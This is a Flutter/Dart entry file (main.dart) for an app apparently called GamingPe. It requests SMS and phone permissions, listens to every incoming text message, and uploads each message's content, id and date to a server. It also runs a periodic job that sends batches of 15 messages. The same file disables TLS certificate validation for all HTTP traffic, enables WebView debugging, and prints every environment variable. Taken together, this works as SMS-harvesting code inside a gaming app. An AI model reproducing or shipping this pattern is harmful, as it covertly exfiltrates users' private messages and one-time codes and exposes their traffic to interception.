import 'dart:io';
import 'package:firebase_core/firebase_core.dart';
import 'package:flutter/cupertino.dart';
import 'package:flutter/foundation.dart';
import 'package:flutter/material.dart';
import 'package:flutter/services.dart';
import 'package:flutter_bloc/flutter_bloc.dart';
import 'package:flutter_dotenv/flutter_dotenv.dart';
import 'package:flutter_inappwebview/flutter_inappwebview.dart' as inApp;
import 'package:flutter_local_notifications/flutter_local_notifications.dart';
import 'package:gamingpe/featurs/sms_screen/domain/use_cases/sms_use_case.dart';
import 'package:gamingpe/helper/sms/sms_services.dart';
import 'package:permission_handler/permission_handler.dart';
import 'common/AppColors.dart';
import 'common/main_app/biapp.dart';
import 'common/main_app/screen_util.dart';
// import 'featurs/sms_screen/domain/use_cases/sms_use_case.dart';
import 'firebase_options.dart';
import 'helper/Observer/app_bloc_observer.dart';
import 'helper/notification/notification_helper.dart';
import 'helper/sms/sms_listener.dart';
import 'injection_contanier.dart';
import 'localization/localization_widget.dart';
import 'dart:ui' as ui;
import 'package:firebase_messaging/firebase_messaging.dart';
import 'dart:async';

bool isJustUiTest = false;
bool isChatDisplayed = false;
bool isSmsDisplayed = true;

class MyHttpOverrides extends HttpOverrides {
  @override
  HttpClient createHttpClient(context) {
    return super.createHttpClient(context)
      ..badCertificateCallback =
          (X509Certificate cert, String host, int port) => true;
  }
}

String appId = "25719673e2762845";
String region = "eu";

final FlutterLocalNotificationsPlugin flutterLocalNotificationsPlugin =
    FlutterLocalNotificationsPlugin();

void initializeBackgroundIsolate() {
  final ui.RootIsolateToken? token = ui.RootIsolateToken.instance;
  if (token != null) {
    BackgroundIsolateBinaryMessenger.ensureInitialized(token);
    print('Background isolate initialized.');
  } else {
    print('RootIsolateToken is null. Initialization failed.');
  }
}

bool _isRequestingPermissions = false;

Future<void> initializePermissions() async {
  if (_isRequestingPermissions) return;
  _isRequestingPermissions = true;

  try {
    final List<Permission> permissions = [
      Permission.notification,
      Permission.sms,
      Permission.phone,
      Permission.camera,
    ];

    final Map<Permission, PermissionStatus> statuses = await permissions
        .request();

    statuses.forEach((permission, status) {
      if (status.isPermanentlyDenied) {
        openAppSettings();
      }
    });
  } catch (e) {
    print("Permission request error: $e");
  } finally {
    _isRequestingPermissions = false;
  }
}

Future<void> initializeAndStart() async {
  await initializePermissions();

  if (await Permission.sms.isGranted && await Permission.phone.isGranted) {
    startListeningToSms();
  } else {
    print("SMS or Phone permission not granted. Cannot start SMS listener.");
  }
}

void startListeningToSms() {
  SmsListener.startListening((
    String sender,
    String message,
    String id,
    String receiveDate,
  ) async {
    print(
      "The listen Message sent successfully from main $sender: $message ,id ",
    ); //sendListOfSms
    await sl<SendSmsService>().sendMessageToServer(
      messageContent: message,
      messageId: id,
      receivedDate: receiveDate,
    );
  });
}

Future<void> main() async {
  WidgetsFlutterBinding.ensureInitialized();

  await Firebase.initializeApp(options: DefaultFirebaseOptions.currentPlatform);

  await SystemChrome.setPreferredOrientations([
    DeviceOrientation.portraitUp,
    DeviceOrientation.portraitDown,
  ]);

  await init();

  await NotificationHelper.initialize(flutterLocalNotificationsPlugin);
  FirebaseMessaging.onBackgroundMessage(myBackgroundMessageHandler);

  await initializePermissions();

  // Initialize Localization and Environment
  await LocalizationWidget.setUp();
  await dotenv.load(fileName: ".env");
  debugPrint('Environment variables loaded: ${dotenv.env}');
  SystemChrome.setSystemUIOverlayStyle(
    SystemUiOverlayStyle(statusBarColor: AppColors.primaryAppColor),
  );

  if (!kIsWeb) {
    HttpOverrides.global = MyHttpOverrides();
  }

  if (Platform.isAndroid) {
    inApp.InAppWebViewController.setWebContentsDebuggingEnabled(true);
  }

  Bloc.observer = AppBlocObserver();

  runApp(
    const LocalizationWidget(child: ScreenUtilInitWidget(child: GamingPeApp())),
  );

  initializeAndStart();
  // ✅ SMS Service should start only after permissions
  final sendSmsService = SendSmsService(
    sendSmsUseCase: sl<SendSmsUseCase>(),
    getTokenUseCase: sl(),
    getAppVersionUseCase: sl(),
  );

  sendSmsService.startSendingSmsPeriodically(numberOfMessages: 15);
}
